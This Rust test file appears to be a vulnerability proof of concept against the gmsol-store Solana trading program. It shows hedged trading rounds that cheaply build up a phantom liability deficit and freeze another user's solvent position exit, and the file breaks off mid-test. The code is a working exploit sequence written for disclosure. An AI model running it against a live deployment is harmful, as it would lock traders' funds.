//! c06da2 — Incomplete payment-branch predicate in
//! `CollateralProcessor::pay_for_fees_excluding_funding` + split
//! `validate_market_balances` causes unbacked liability accounting &
//! non-self-healing `InvalidTokenBalance` position-exit / liquidation freeze.
//!
//! All three integration tests run against the real, unmodified `gmsol-store`
//! BPF program (`Gmso1uvJnLbawvw7yezdfCDcPydwW2s2iqG3w6MDucLo`) on a local
//! validator with realistic mainnet-parity fee parameters (`0.05%` order fee,
//! `37%` fee receiver factor, default `LiquidationFeeFactor = 0.20%`, default
//! `MinCollateralFactorForLiquidation = 0.50%`) and natural ~10% price moves.

use std::collections::HashMap;
use std::time::{SystemTime, UNIX_EPOCH};

use anchor_spl::associated_token::spl_associated_token_account::get_associated_token_address;
use anchor_spl::token::TokenAccount;
use gmsol_chainlink_datastreams::chainlink_data_streams_report::{
    feed_id::ID as ReportId, report::v3::ReportDataV3,
};
use gmsol_sdk::client::ops::OracleOps;
use gmsol_sdk::client::pull_oracle::PullOraclePriceConsumer;
use gmsol_sdk::constants::MARKET_USD_UNIT;
use gmsol_sdk::ops::{ExchangeOps, MarketOps};
use gmsol_sdk::Client;
use gmsol_solana_utils::make_bundle_builder::MakeBundleBuilder;
use gmsol_solana_utils::signer::SignerRef;
use gmsol_utils::market::MarketConfigKey;
use gmsol_utils::oracle::PriceProviderKind;
use num_bigint::BigInt;
use solana_sdk::pubkey::Pubkey;

use crate::anchor_test::setup::{current_deployment, CurrentOrderTimestamp, Deployment};

/// Chainlink Data Streams feed id configured for `fETH` in the test deployment.
const ETH_CHAINLINK_FEED_ID: [u8; 32] = [
    0x00, 0x03, 0x59, 0x84, 0x3a, 0x54, 0x3e, 0xe2, 0xfe, 0x41, 0x4d, 0xc1, 0x4c, 0x7e, 0x79, 0x20,
    0xef, 0x10, 0xf4, 0x37, 0x29, 0x90, 0xb7, 0x9d, 0x63, 0x61, 0xcd, 0xc0, 0xdd, 0x1b, 0xa7, 0x82,
];

/// Chainlink Data Streams feed id configured for `USDH` in the test deployment.
const USDT_CHAINLINK_FEED_ID: [u8; 32] = [
    0x00, 0x03, 0x28, 0x74, 0x07, 0x72, 0x16, 0x15, 0x59, 0x26, 0xe2, 0x6c, 0x15, 0x9c, 0x1c, 0x20,
    0xa5, 0x72, 0x92, 0x13, 0x71, 0xd9, 0xde, 0x60, 0x5f, 0xe9, 0x63, 0x3e, 0x48, 0xd1, 0x36, 0xf9,
];

const USDH_PRICE_1E18: u128 = 1_000_000_000_000_000_000; // $1.00
const FETH_ENTRY_PRICE_1E18: u128 = 1_500_000_000_000_000_000_000; // $1,500.00

/// Mainnet-parity fee constants (`MARKET_USD_UNIT = 1e20` = 100%).
const ORDER_FEE_5_BPS: u128 = 50_000_000_000_000_000; // 0.05%
const ORDER_FEE_RECEIVER_37_PCT: u128 = 37_000_000_000_000_000_000; // 37%

/// Build a full (uncompressed) Chainlink Data Streams V3 report blob accepted
/// by the in-repo mock Chainlink verifier and decoded by `gmsol-store`.
fn craft_full_report_v3(feed_id: [u8; 32], price_1e18: u128, ts: u32, expires_at: u32) -> Vec<u8> {
    let p = BigInt::from(price_1e18);
    let data = ReportDataV3 {
        feed_id: ReportId(feed_id),
        valid_from_timestamp: ts,
        observations_timestamp: ts,
        native_fee: BigInt::from(0u8),
        link_fee: BigInt::from(0u8),
        expires_at,
        benchmark_price: p.clone(),
        bid: p.clone(),
        ask: p,
    };
    let blob = data.abi_encode().expect("abi encode v3 report");

    let mut payload = Vec::with_capacity(96 + 64 + blob.len());
    payload.extend_from_slice(&[0u8; 96]);
    let mut offset = [0u8; 32];
    offset[24..32].copy_from_slice(&128u64.to_be_bytes());
    payload.extend_from_slice(&offset);
    let mut length = [0u8; 32];
    length[24..32].copy_from_slice(&(blob.len() as u64).to_be_bytes());
    payload.extend_from_slice(&length);
    payload.extend_from_slice(&blob);
    payload
}

fn now_unix() -> u32 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs() as u32
}

#[allow(clippy::too_many_arguments)]
async fn init_and_post_feed(
    client: &Client<SignerRef>,
    store: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    token: &Pubkey,
    feed_id_bytes: [u8; 32],
    index: u16,
    price_1e18: u128,
    ts: u32,
    expires_at: u32,
) -> eyre::Result<Pubkey> {
    let feed_id = Pubkey::new_from_array(feed_id_bytes);
    let (rpc, feed) = client.initialize_price_feed(
        store,
        index,
        PriceProviderKind::ChainlinkDataStreams,
        token,
        &feed_id,
    );
    rpc.send().await?;
    let report = craft_full_report_v3(feed_id_bytes, price_1e18, ts, expires_at);
    client
        .update_price_feed_with_chainlink(store, &feed, verifier, access_controller, &report)?
        .send_without_preflight()
        .await?;
    Ok(feed)
}

#[allow(clippy::too_many_arguments)]
async fn execute_order_offline(
    deployment: &Deployment,
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    oracle: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    feth: &Pubkey,
    usdh: &Pubkey,
    order: &Pubkey,
    feth_price_1e18: u128,
    base_index: u16,
) -> eyre::Result<()> {
    let now = now_unix();
    let expires_at = now + 86_400;
    let feth_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        feth,
        ETH_CHAINLINK_FEED_ID,
        base_index,
        feth_price_1e18,
        now,
        expires_at,
    )
    .await?;
    let usdh_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        usdh,
        USDT_CHAINLINK_FEED_ID,
        base_index + 1,
        USDH_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);

    let mut builder = keeper.execute_order(store, oracle, order, false)?;
    builder
        .add_alt(deployment.common_alt().clone())
        .add_alt(deployment.market_alt().clone());
    let mut exec = CurrentOrderTimestamp {
        execute: &mut builder,
        clock_client: keeper,
    };
    exec.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    exec.build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    Ok(())
}

#[allow(clippy::too_many_arguments)]
async fn liquidate_offline(
    deployment: &Deployment,
    keeper: &Client<SignerRef>,
    oracle: &Pubkey,
    store: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    feth: &Pubkey,
    usdh: &Pubkey,
    position: &Pubkey,
    feth_price_1e18: u128,
    base_index: u16,
) -> eyre::Result<()> {
    let now = now_unix();
    let expires_at = now + 86_400;
    let feth_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        feth,
        ETH_CHAINLINK_FEED_ID,
        base_index,
        feth_price_1e18,
        now,
        expires_at,
    )
    .await?;
    let usdh_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        usdh,
        USDT_CHAINLINK_FEED_ID,
        base_index + 1,
        USDH_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);

    let mut builder = keeper.liquidate(oracle, position)?;
    builder.recent_timestamp(Deployment::clock_timestamp(keeper).await?);
    builder.add_alt(deployment.common_alt().clone());
    builder.add_alt(deployment.market_alt().clone());
    builder.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    builder
        .build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    Ok(())
}

#[derive(Debug, Clone, Copy)]
struct ShortSideSnapshot {
    primary_short: u128,
    swap_impact_short: u128,
    claimable_fee_short: u128,
    expected_min_short: u128,
    collateral_sum_short: u128,
    counter_short: u64,
    vault_balance: u64,
}

impl ShortSideSnapshot {
    fn total_liabilities(&self) -> u128 {
        self.expected_min_short + self.collateral_sum_short
    }

    fn deficit(&self) -> u128 {
        self.total_liabilities()
            .saturating_sub(self.counter_short as u128)
    }
}

async fn snap_short_side(
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    market_token: &Pubkey,
    usdh_vault: &Pubkey,
) -> eyre::Result<ShortSideSnapshot> {
    let m = keeper.market_by_token(store, market_token).await?;
    let primary_short = m.state.pools.primary.pool.short_token_amount;
    let swap_impact_short = m.state.pools.swap_impact.pool.short_token_amount;
    let claimable_fee_short = m.state.pools.claimable_fee.pool.short_token_amount;
    let expected_min_short = primary_short + swap_impact_short + claimable_fee_short;
    let collateral_sum_short = m.state.pools.collateral_sum_for_long.pool.short_token_amount
        + m.state.pools.collateral_sum_for_short.pool.short_token_amount;
    let counter_short = m.state.other.short_token_balance;
    let vault_balance = keeper
        .account::<TokenAccount>(usdh_vault)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    Ok(ShortSideSnapshot {
        primary_short,
        swap_impact_short,
        claimable_fee_short,
        expected_min_short,
        collateral_sum_short,
        counter_short,
        vault_balance,
    })
}

fn assert_invalid_token_balance(err: &eyre::Report, context: &str) {
    let msg = format!("{err:?}");
    assert!(
        msg.contains("InvalidTokenBalance")
            || msg.contains("0x1776")
            || msg.contains("6006")
            || msg.contains("min token balance"),
        "{context}: expected InvalidTokenBalance (AnchorError 6006 / 0x1776), got: {msg}"
    );
}

/// Apply realistic mainnet-parity order fee config (`0.05%` order fee, `37%`
/// fee receiver factor) while keeping default `LiquidationFeeFactor` (`0.20%`)
/// and default `MinCollateralFactorForLiquidation` (`0.50%`) untouched.
async fn configure_mainnet_parity_fees(
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    market_token: &Pubkey,
) -> eyre::Result<()> {
    for (key, val) in [
        (
            MarketConfigKey::OrderFeeFactorForPositiveImpact,
            ORDER_FEE_5_BPS,
        ),
        (
            MarketConfigKey::OrderFeeFactorForNegativeImpact,
            ORDER_FEE_5_BPS,
        ),
        (
            MarketConfigKey::OrderFeeReceiverFactor,
            ORDER_FEE_RECEIVER_37_PCT,
        ),
    ] {
        keeper
            .update_market_config_by_key(store, market_token, key, &val)?
            .send_without_preflight()
            .await?;
    }
    Ok(())
}

/// Ensure the `fETH/fETH/USDH` market has realistic liquidity seeded if empty.
#[allow(clippy::too_many_arguments)]
async fn ensure_liquidity_seeded(
    deployment: &Deployment,
    user: &Client<SignerRef>,
    keeper: &Client<SignerRef>,
    store: &Pubkey,
    oracle: &Pubkey,
    verifier: &Pubkey,
    access_controller: &Pubkey,
    market_token: &Pubkey,
    feth: &Pubkey,
    usdh: &Pubkey,
    usdh_vault: &Pubkey,
    base_index: u16,
) -> eyre::Result<()> {
    let snap = snap_short_side(keeper, store, market_token, usdh_vault).await?;
    if snap.primary_short > 0 {
        return Ok(());
    }

    // Seed 100 fETH ($150,000) and 150,000 USDH ($150,000).
    let long_seed = 100_000_000u64;
    let short_seed = 150_000_000_000u64;
    deployment
        .mint_or_transfer_to_user("fETH", Deployment::DEFAULT_USER, long_seed)
        .await?;
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, short_seed)
        .await?;
    let (rpc, deposit) = user
        .create_deposit(store, market_token)
        .long_token(long_seed, None, None)
        .short_token(short_seed, None, None)
        .build_with_address()
        .await?;
    rpc.send_without_preflight().await?;

    let now = now_unix();
    let expires_at = now + 86_400;
    let feth_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        feth,
        ETH_CHAINLINK_FEED_ID,
        base_index,
        FETH_ENTRY_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let usdh_feed = init_and_post_feed(
        keeper,
        store,
        verifier,
        access_controller,
        usdh,
        USDT_CHAINLINK_FEED_ID,
        base_index + 1,
        USDH_PRICE_1E18,
        now,
        expires_at,
    )
    .await?;
    let mut map: HashMap<Pubkey, Pubkey> = HashMap::new();
    map.insert(Pubkey::new_from_array(ETH_CHAINLINK_FEED_ID), feth_feed);
    map.insert(Pubkey::new_from_array(USDT_CHAINLINK_FEED_ID), usdh_feed);
    let mut ed = keeper.execute_deposit(store, oracle, &deposit, false);
    ed.process_feeds(PriceProviderKind::ChainlinkDataStreams, map)?;
    ed.build()
        .await?
        .build()?
        .send_all(false)
        .await
        .map_err(|(_, e)| e)?;
    Ok(())
}

// ===========================================================================
// Test 1: Direct SPL vault donation cannot repair `state.other.*_token_balance`
// ===========================================================================
#[tokio::test]
async fn c06da2_spl_donation_cannot_repair_internal_counter() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c06da2_donation");
    let _enter = span.enter();

    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let market_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH market token must exist");
    let feth = deployment.token("fETH").expect("fETH must exist");

    let amount = 1_000_000u64;
    deployment
        .mint_or_transfer_to_user("fETH", Deployment::DEFAULT_KEEPER, amount * 2)
        .await?;
    let source = get_associated_token_address(&keeper.payer(), &feth.address);
    let vault = keeper.find_market_vault_address(store, &feth.address);

    let read_counter = |label: &'static str| {
        let keeper = &keeper;
        async move {
            let m = keeper.market_by_token(store, market_token).await?;
            let counter = m.state.other.long_token_balance;
            let v = keeper
                .account::<TokenAccount>(&vault)
                .await?
                .map(|a| a.amount)
                .unwrap_or(0);
            tracing::info!(label, internal_counter = counter, vault_balance = v, "STATE");
            Ok::<(u64, u64), eyre::Error>((counter, v))
        }
    };

    let (counter_0, vault_0) = read_counter("before donation").await?;

    // Direct SPL transfer straight into the shared market vault.
    {
        use anchor_spl::token::{spl_token::instruction, ID};
        let ix = instruction::transfer(&ID, &source, &vault, &keeper.payer(), &[], amount)?;
        let sig = keeper
            .store_transaction()
            .pre_instruction(ix, true)
            .send_without_preflight()
            .await
            .map_err(|e| eyre::eyre!("donation transfer failed: {e}"))?;
        tracing::info!(%sig, amount, "donated tokens directly into the market vault");
    }

    let (counter_1, vault_1) = read_counter("after SPL donation").await?;
    assert_eq!(
        vault_1,
        vault_0 + amount,
        "the SPL donation physically increased the vault balance"
    );
    assert_eq!(
        counter_1, counter_0,
        "the internal counter that validate_market_balances reads is UNCHANGED by a direct SPL donation"
    );

    // Keeper-only `market_transfer_in`: the ONLY path that moves the counter.
    let sig = keeper
        .fund_market(store, market_token, &source, amount, Some(&feth.address))
        .await?
        .send()
        .await?;
    tracing::info!(%sig, amount, "keeper executed market_transfer_in");

    let (counter_2, vault_2) = read_counter("after keeper market_transfer_in").await?;
    assert_eq!(
        counter_2,
        counter_1 + amount,
        "only the keeper-only market_transfer_in credits the internal counter"
    );
    assert_eq!(
        vault_2,
        vault_1 + amount,
        "vault also rose by the keeper deposit"
    );

    tracing::info!(
        "c06da2 donation test confirmed: {} SPL donation left internal counter at {} \
         (vault={}); only keeper market_transfer_in moved counter to {}.",
        amount,
        counter_1,
        vault_1,
        counter_2
    );

    Ok(())
}

// ===========================================================================
// Test 2: Realistic, zero-cheat 2-position cascade — committed phantom fee
// credit freezes an independent solvent trader's position exit until keeper
// intervention (`market_transfer_in`).
// ===========================================================================
#[tokio::test]
async fn c06da2_committed_phantom_credit_freezes_solvent_position() -> eyre::Result<()> {
    let deployment = current_deployment().await?;
    let _guard = deployment.use_accounts().await?;
    let span = tracing::info_span!("c06da2_cascade");
    let _enter = span.enter();

    let user_a = deployment.user_client(Deployment::DEFAULT_USER)?;
    let user_b = deployment.user_client(Deployment::USER_1)?;
    let keeper = deployment.user_client(Deployment::DEFAULT_KEEPER)?;
    let store = &deployment.store;
    let oracle = &deployment.oracle();
    let verifier = &deployment.chainlink_verifier_program;
    let access_controller = &deployment.chainlink_access_controller;

    let market_token = deployment
        .market_token("fETH", "fETH", "USDH")
        .expect("fETH/fETH/USDH market token must exist");
    let feth = deployment.token("fETH").expect("fETH must exist");
    let usdh = deployment.token("USDH").expect("USDH must exist");
    let usdh_vault = keeper.find_market_vault_address(store, &usdh.address);

    // Realistic mainnet-parity fees ONLY (no LiquidationFeeFactor or MCFL overrides).
    configure_mainnet_parity_fees(&keeper, store, market_token).await?;
    ensure_liquidity_seeded(
        &deployment,
        &user_a,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        market_token,
        &feth.address,
        &usdh.address,
        &usdh_vault,
        200,
    )
    .await?;

    let s0 = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(
        primary_short = s0.primary_short,
        swap_impact_short = s0.swap_impact_short,
        claimable_fee_short = s0.claimable_fee_short,
        expected_min_short = s0.expected_min_short,
        collateral_sum_short = s0.collateral_sum_short,
        counter_short = s0.counter_short,
        vault_balance = s0.vault_balance,
        "STEP 0: initial zero-slack short-side state"
    );
    assert_eq!(
        s0.counter_short as u128,
        s0.total_liabilities(),
        "market must start at literal zero slack on short (USDH) side"
    );

    let size_usd: u128 = 10 * MARKET_USD_UNIT; // $10.00 position size

    // ---- Step 1 (Solvent Position B): USER_1 opens Long ($1,000 USDH col, $10 size) ----
    let col_b: u64 = 1_000_000_000; // $1,000.00 USDH (6 dec)
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::USER_1, col_b)
        .await?;
    let (rpc, order_b_open, pos_b) = user_b
        .market_increase(store, market_token, false, col_b, true, size_usd)
        .build_with_addresses()
        .await?;
    let pos_b = pos_b.expect("position B address");
    rpc.send_without_preflight().await?;
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_open,
        FETH_ENTRY_PRICE_1E18,
        202,
    )
    .await?;
    let pos_b_state = keeper.position(&pos_b).await?;
    tracing::info!(
        %pos_b,
        collateral = pos_b_state.state.collateral_amount,
        size_in_usd = pos_b_state.state.size_in_usd,
        size_in_tokens = pos_b_state.state.size_in_tokens,
        "STEP 1: USER_1 opened solvent Position B ($1,000 col, $10 size)"
    );

    // ---- Steps 2–3: 3 HEDGED compounding real on-chain closes at 3 differing collateral amounts ----
    // ZERO oracle calibration: exact round prices $1,500.00 -> $1,350.00 (-10.00%).
    // Each round opens BOTH a $10.50 Long (differing deposit: $1.06100, $1.06135, $1.06170)
    // AND an offsetting $10.50 Short hedge ($1.06135), then closes both at $1,350.00.
    // The Long hits floor-to-zero and compounds the deficit beyond 1 raw PnL token (> 1,350),
    // while the Short hedge offsets the directional loss so net attacker cost is only ~$0.02/round in fees.
    let size_usd_a: u128 = 105 * MARKET_USD_UNIT / 10; // $10.50 -> 6,999 raw fETH at $1,500
    let feth_exit_price_1e18: u128 = 1_350_000_000_000_000_000_000; // $1,350.00 exact
    let feth_rebound_price_1e18: u128 = 1_600_000_000_000_000_000_000; // $1,600.00 exact (+6.67%)
    let compounding_cols: [u64; 3] = [1_061_000, 1_061_350, 1_061_700];
    let hedge_col: u64 = 1_061_350;
    let mut prev_deficit: u128 = 0;

    let user_a_usdh_ata_track = get_associated_token_address(&user_a.payer(), &usdh.address);
    let user_a_usdh_start = keeper
        .account::<TokenAccount>(&user_a_usdh_ata_track)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    let mut total_minted_to_attacker: u64 = 0;

    for (round, &col_a) in compounding_cols.iter().enumerate() {
        let ts_open_l: u16 = 204 + (round as u16) * 8;
        let ts_open_s: u16 = ts_open_l + 2;
        let ts_close_l: u16 = ts_open_l + 4;
        let ts_close_s: u16 = ts_open_l + 6;

        let round_mint = col_a + hedge_col;
        deployment
            .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, round_mint)
            .await?;
        total_minted_to_attacker += round_mint;

        // Open Long (triggers c06da2 on -10% drop)
        let (rpc, order_a_open, pos_a) = user_a
            .market_increase(store, market_token, false, col_a, true, size_usd_a)
            .build_with_addresses()
            .await?;
        let pos_a = pos_a.expect("position A address");
        rpc.send_without_preflight().await?;
        execute_order_offline(
            &deployment,
            &keeper,
            store,
            oracle,
            verifier,
            access_controller,
            &feth.address,
            &usdh.address,
            &order_a_open,
            FETH_ENTRY_PRICE_1E18,
            ts_open_l,
        )
        .await?;

        // Open offsetting Short hedge (captures +$1.05 directional profit on -10% drop)
        let (rpc, order_hedge_open, _) = user_a
            .market_increase(store, market_token, false, hedge_col, false, size_usd_a)
            .build_with_addresses()
            .await?;
        rpc.send_without_preflight().await?;
        execute_order_offline(
            &deployment,
            &keeper,
            store,
            oracle,
            verifier,
            access_controller,
            &feth.address,
            &usdh.address,
            &order_hedge_open,
            FETH_ENTRY_PRICE_1E18,
            ts_open_s,
        )
        .await?;

        // Close Long at exact round $1,350.00 -> commits phantom deficit
        let (rpc, order_a_close) = user_a
            .market_decrease(store, market_token, false, 0, true, size_usd_a)
            .build_with_address()
            .await?;
        rpc.send_without_preflight().await?;
        execute_order_offline(
            &deployment,
            &keeper,
            store,
            oracle,
            verifier,
            access_controller,
            &feth.address,
            &usdh.address,
            &order_a_close,
            feth_exit_price_1e18,
            ts_close_l,
        )
        .await?;

        // Close Short hedge at exact round $1,350.00 -> recovers directional loss in USDH
        let (rpc, order_hedge_close) = user_a
            .market_decrease(store, market_token, false, 0, false, size_usd_a)
            .build_with_address()
            .await?;
        rpc.send_without_preflight().await?;
        execute_order_offline(
            &deployment,
            &keeper,
            store,
            oracle,
            verifier,
            access_controller,
            &feth.address,
            &usdh.address,
            &order_hedge_close,
            feth_exit_price_1e18,
            ts_close_s,
        )
        .await?;

        let s_round = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
        let cur_deficit = s_round.deficit();
        let added = cur_deficit.saturating_sub(prev_deficit);
        tracing::info!(
            round = round + 1,
            %pos_a,
            col_a,
            added_deficit = added,
            cumulative_deficit = cur_deficit,
            "STEP 3 COMPOUNDING CLOSE: real on-chain hedged close at exact round $1,350.00 added phantom deficit"
        );
        assert!(
            added > 0,
            "round {} (col_a={col_a}) must add > 0 phantom deficit, got added=0",
            round + 1
        );
        prev_deficit = cur_deficit;
    }

    let user_a_usdh_end = keeper
        .account::<TokenAccount>(&user_a_usdh_ata_track)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    let attacker_net_usdh_cost = (user_a_usdh_start + total_minted_to_attacker)
        .saturating_sub(user_a_usdh_end);

    let s_after_a = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    let committed_deficit = s_after_a.deficit();
    let single_pnl_unit_window = feth_exit_price_1e18 / USDH_PRICE_1E18; // 1,350 raw USDH
    tracing::info!(
        ?s_after_a,
        total_liabilities = s_after_a.total_liabilities(),
        committed_deficit,
        single_pnl_unit_window,
        attacker_net_usdh_cost,
        "STEP 3 COMMITTED: 3 hedged closes exceeded 1 full raw PnL token ({committed_deficit} > {single_pnl_unit_window}) for net fee cost {attacker_net_usdh_cost} raw USDH"
    );
    assert!(
        committed_deficit > single_pnl_unit_window,
        "compounding deficit ({committed_deficit}) must strictly exceed 1 raw PnL token ({single_pnl_unit_window})"
    );
    assert!(
        attacker_net_usdh_cost < 100_000,
        "hedged 3-round attack must cost < $0.10 net in fees, got {attacker_net_usdh_cost}"
    );

    // ---- Step 4: Solvent USER_1 submits normal full market_decrease -> REVERTS InvalidTokenBalance ----
    let (rpc, order_b_close) = user_b
        .market_decrease(store, market_token, false, 0, true, size_usd)
        .build_with_address()
        .await?;
    rpc.send_without_preflight().await?;

    let step4_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_exit_price_1e18,
        238,
    )
    .await;
    let step4_err = step4_res.expect_err("Step 4a: USER_1 solvent exit MUST revert with InvalidTokenBalance");
    tracing::info!(error = %format!("{step4_err:?}"), "STEP 4a FROZEN ($1,350): USER_1 solvent full close reverted");
    assert_invalid_token_balance(&step4_err, "Step 4a (USER_1 solvent exit at $1,350)");

    // ---- Step 4b (Persistence across successive price updates): move fETH to $1,600 (+6.67% profit) ----
    // Unlike an uncommitted liquidation revert, a committed phantom deficit persists at ALL future prices.
    let step4b_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_rebound_price_1e18,
        240,
    )
    .await;
    let step4b_err = step4b_res.expect_err("Step 4b: USER_1 solvent exit MUST STILL revert at $1,600");
    tracing::info!(error = %format!("{step4b_err:?}"), "STEP 4b STILL FROZEN ($1,600 profit): deficit persists across all prices");
    assert_invalid_token_balance(&step4b_err, "Step 4b (USER_1 solvent exit at $1,600)");

    // ---- Step 5: Direct SPL donation of 1,000,000 USDH fails to unfreeze USER_1 ----
    let donation_amount: u64 = 1_000_000;
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::DEFAULT_USER, donation_amount)
        .await?;
    let user_a_usdh_ata = get_associated_token_address(&user_a.payer(), &usdh.address);
    {
        use anchor_spl::token::{spl_token::instruction, ID};
        let ix = instruction::transfer(
            &ID,
            &user_a_usdh_ata,
            &usdh_vault,
            &user_a.payer(),
            &[],
            donation_amount,
        )?;
        let sig = user_a
            .store_transaction()
            .pre_instruction(ix, true)
            .send_without_preflight()
            .await
            .map_err(|e| eyre::eyre!("SPL donation failed: {e}"))?;
        tracing::info!(%sig, donation_amount, "STEP 5: donated 1,000,000 USDH directly to market vault");
    }

    let s_after_donation = snap_short_side(&keeper, store, market_token, &usdh_vault).await?;
    tracing::info!(?s_after_donation, "STEP 5 STATE after direct SPL donation");
    assert_eq!(
        s_after_donation.vault_balance,
        s_after_a.vault_balance + donation_amount,
        "vault balance must increase by direct SPL donation"
    );
    assert_eq!(
        s_after_donation.counter_short, s_after_a.counter_short,
        "internal short_token_balance counter MUST remain unchanged after direct SPL donation"
    );

    let step5_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_exit_price_1e18,
        242,
    )
    .await;
    let step5_err = step5_res.expect_err("Step 5: USER_1 solvent exit MUST STILL revert after SPL donation");
    tracing::info!(error = %format!("{step5_err:?}"), "STEP 5 STILL FROZEN: SPL donation did not clear InvalidTokenBalance");
    assert_invalid_token_balance(&step5_err, "Step 5 (after SPL donation)");

    // ---- Step 5a (OI-capped / reduce-only mode): sacrificial workaround BLOCKED -> 100% of $1,000 frozen ----
    // When a market hits its OI cap or enters close-only wind-down (MaxOpenInterestForShort = 0),
    // USER_1 cannot open a sacrificial opposite-side Short to mask the deficit: market_increase reverts,
    // leaving 100% of USER_1's $1,000 solvent position completely unwithdrawable.
    let dummy_col: u64 = 1_050_000; // $1.05 USDH minimal sacrificial Short position
    deployment
        .mint_or_transfer_to_user("USDH", Deployment::USER_1, dummy_col)
        .await?;
    let (rpc, order_dummy_open, pos_dummy) = user_b
        .market_increase(store, market_token, false, dummy_col, false, size_usd)
        .build_with_addresses()
        .await?;
    let pos_dummy = pos_dummy.expect("sacrificial short position address");
    rpc.send_without_preflight().await?;

    keeper
        .update_market_config_by_key(
            store,
            market_token,
            MarketConfigKey::MaxOpenInterestForShort,
            &0u128,
        )?
        .send_without_preflight()
        .await?;
    let step5a_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_dummy_open,
        feth_exit_price_1e18,
        245,
    )
    .await;
    let step5a_err = step5a_res.expect_err(
        "Step 5a: sacrificial Short MUST revert when MaxOpenInterestForShort == 0 (OI-capped/reduce-only)",
    );
    tracing::info!(
        error = %format!("{step5a_err:?}"),
        "STEP 5a OI-CAP/REDUCE-ONLY CONFIRMED: sacrificial Short blocked; 100% of USER_1's $1,000 position remains frozen"
    );

    // Restore open-market OI cap to test Step 5b (open-market masking bound).
    keeper
        .update_market_config_by_key(
            store,
            market_token,
            MarketConfigKey::MaxOpenInterestForShort,
            &(u128::MAX / 2),
        )?
        .send_without_preflight()
        .await?;

    // ---- Step 5b (Open-market masking): sacrificial $1.05 Short unblocks $1,000 Long, but ITSELF stays frozen ----
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_dummy_open,
        feth_exit_price_1e18,
        247,
    )
    .await?;

    let user_b_usdh_ata = get_associated_token_address(&user_b.payer(), &usdh.address);
    let user_b_usdh_before = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);

    // USER_1's $1,000 Long now exits because the $1.05 Short masks the compounded deficit.
    execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_b_close,
        feth_exit_price_1e18,
        249,
    )
    .await?;
    let user_b_usdh_after = keeper
        .account::<TokenAccount>(&user_b_usdh_ata)
        .await?
        .map(|a| a.amount)
        .unwrap_or(0);
    let returned_to_user_b = user_b_usdh_after - user_b_usdh_before;
    assert!(
        returned_to_user_b > 990_000_000,
        "USER_1 $1,000 Long must exit once masked by sacrificial Short, got {returned_to_user_b}"
    );
    tracing::info!(
        %pos_dummy,
        returned_to_user_b,
        "STEP 5b MASKED: sacrificial $1.05 Short unblocked $1,000 Long, but deficit remains committed"
    );

    // Attempting to close the sacrificial $1.05 Short STILL reverts InvalidTokenBalance (0x1776)!
    let (rpc, order_dummy_close) = user_b
        .market_decrease(store, market_token, false, 0, false, size_usd)
        .build_with_address()
        .await?;
    rpc.send_without_preflight().await?;
    let step5b_res = execute_order_offline(
        &deployment,
        &keeper,
        store,
        oracle,
        verifier,
        access_controller,
        &feth.address,
        &usdh.address,
        &order_dummy_close,
        feth_exit_price_1e18,
        251,
    )
    .await;
